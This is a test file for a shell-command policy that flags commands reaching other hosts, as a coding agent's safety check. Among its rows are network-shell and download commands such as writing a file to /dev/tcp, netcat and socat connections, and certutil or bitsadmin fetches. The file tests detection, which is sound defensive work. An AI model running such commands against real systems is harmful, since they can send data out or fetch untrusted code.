import { describe, expect, it } from 'vitest';
import { classifyShellCommand, type ShellSecretCheck } from '../../src/tools/shellPolicy';

/**
 * Item 3 of the 2026-12-30 security audit: a command that reaches another host must
 * set `networkReaching`, because a chat that has taken in outside content gets a card
 * on it. Each row is one command in one shell. The "stays free" rows are the same
 * table, so a fix that over-matches a verb fails here as well.
 */
const ctx = (shell: 'bash' | 'pwsh'): ShellSecretCheck =>
  shell === 'bash'
    ? { home: '/home/someone', cwd: '/work/repo', platform: 'linux' }
    : { home: 'C:/Users/someone', cwd: 'C:/work/repo', platform: 'win32' };

const reaches = (command: string, shell: 'bash' | 'pwsh') =>
  classifyShellCommand(command, shell, ctx(shell)).networkReaching === true;

describe('a command that reaches another host sets networkReaching', () => {
  const reachRows: Array<[command: string, shell: 'bash' | 'pwsh']> = [
    // The first list from the audit.
    ['npm i lodash', 'bash'],
    ['yarn', 'bash'],
    ['bun add x', 'bash'],
    ['uv pip install x', 'bash'],
    ['cargo install x', 'bash'],
    ['gh gist create f', 'bash'],
    ['gh pr create', 'bash'],
    ['nc host 80', 'bash'],
    ['nslookup x.com', 'bash'],
    ['dig x.com', 'bash'],
    ['cat f > /dev/tcp/1.2.3.4/80', 'bash'],
    ['irm http://x', 'pwsh'],
    ['Start-BitsTransfer http://x f', 'pwsh'],
    ['certutil -urlcache -f http://x f', 'pwsh'],
    ['bitsadmin /transfer j http://x f', 'pwsh'],
    // The second list.
    ['npm up', 'bash'],
    ['npm un x', 'bash'],
    ['npm exec x', 'bash'],
    ['yarn dlx x', 'bash'],
    ['yarn global add x', 'bash'],
    ['pnpm dlx x', 'bash'],
    ['bun i', 'bash'],
    ['bunx x', 'bash'],
    ['uv add x', 'bash'],
    ['uvx x', 'bash'],
    ['pipx install x', 'bash'],
    ['pip3 install x', 'bash'],
    ['python -m pip install x', 'bash'],
    ['poetry add x', 'bash'],
    ['cargo publish', 'bash'],
    ['gh issue create', 'bash'],
    ['gh repo clone a/b', 'bash'],
    ['ncat h 1', 'bash'],
    ['netcat h 1', 'bash'],
    ['socat - TCP:h:1', 'bash'],
    ['telnet h', 'bash'],
    ['ftp h', 'bash'],
    ['host x.com', 'bash'],
    ['whois x.com', 'bash'],
    ['Resolve-DnsName x.com', 'pwsh'],
    ['echo x > /dev/udp/1.2.3.4/53', 'bash'],
    ['powershell -c "irm http://x"', 'pwsh'],
    // Flag-led and option-led spellings of the same verbs.
    ['yarn --frozen-lockfile', 'bash'],
    ['gh pr create --title x', 'bash'],
    ['gh -R owner/repo pr create', 'bash'],
    ['python3 -m pip install x', 'bash'],
  ];

  it.each(reachRows)('%s (%s) reaches another host', (command, shell) => {
    expect(reaches(command, shell)).toBe(true);
  });

  const freeRows: Array<[command: string, shell: 'bash' | 'pwsh']> = [
    ['npm test', 'bash'],
    ['npm run build', 'bash'],
    ['git status', 'bash'],
    ['cargo build', 'bash'],
    ['cargo test', 'bash'],
    ['echo host', 'bash'],
    ['git commit -m "host"', 'bash'],
    ['pip list', 'bash'],
    ['gh pr view 1', 'bash'],
    ['gh repo view', 'bash'],
    ['gh issue list', 'bash'],
    ['uv run pytest', 'bash'],
    ['python -m pytest', 'bash'],
    ['yarn --version', 'bash'],
    ['yarn -v', 'bash'],
    ['yarn --help', 'bash'],
    ['yarn -h', 'bash'],
    ['yarn test', 'bash'],
    ['yarn run build', 'bash'],
    ['npm run build', 'pwsh'],
  ];

  it.each(freeRows)('%s (%s) stays off the network flag', (command, shell) => {
    expect(reaches(command, shell)).toBe(false);
  });
});

describe('network follow-ups: pnpm i, py -m pip, uv tool install (follow-up)', () => {
  const followReach: Array<[command: string, shell: 'bash' | 'pwsh']> = [
    ['pnpm i', 'bash'],
    ['pnpm i', 'pwsh'],
    ['py -m pip install x', 'bash'],
    ['py -m pip install x', 'pwsh'],
    ['uv tool install x', 'bash'],
    ['uv tool install x', 'pwsh'],
  ];
  it.each(followReach)('%s (%s) reaches another host', (command, shell) => {
    expect(reaches(command, shell)).toBe(true);
  });

  // A program named like an Object.prototype key must not reach a prototype member:
  // the lookup used to return Object's own function and throw on `.has`.
  const prototypeFree: Array<[command: string, shell: 'bash' | 'pwsh']> = [
    ['constructor install x', 'bash'],
    ['constructor install x', 'pwsh'],
    ['toString add x', 'bash'],
    ['__proto__ install x', 'bash'],
    ['hasOwnProperty install x', 'bash'],
    ['valueOf install', 'pwsh'],
    ['py -m pytest', 'bash'],
    ['uv tool list', 'bash'],
  ];
  it.each(prototypeFree)(
    '%s (%s) stays off the network flag and does not throw',
    (command, shell) => {
      expect(reaches(command, shell)).toBe(false);
    },
  );
});
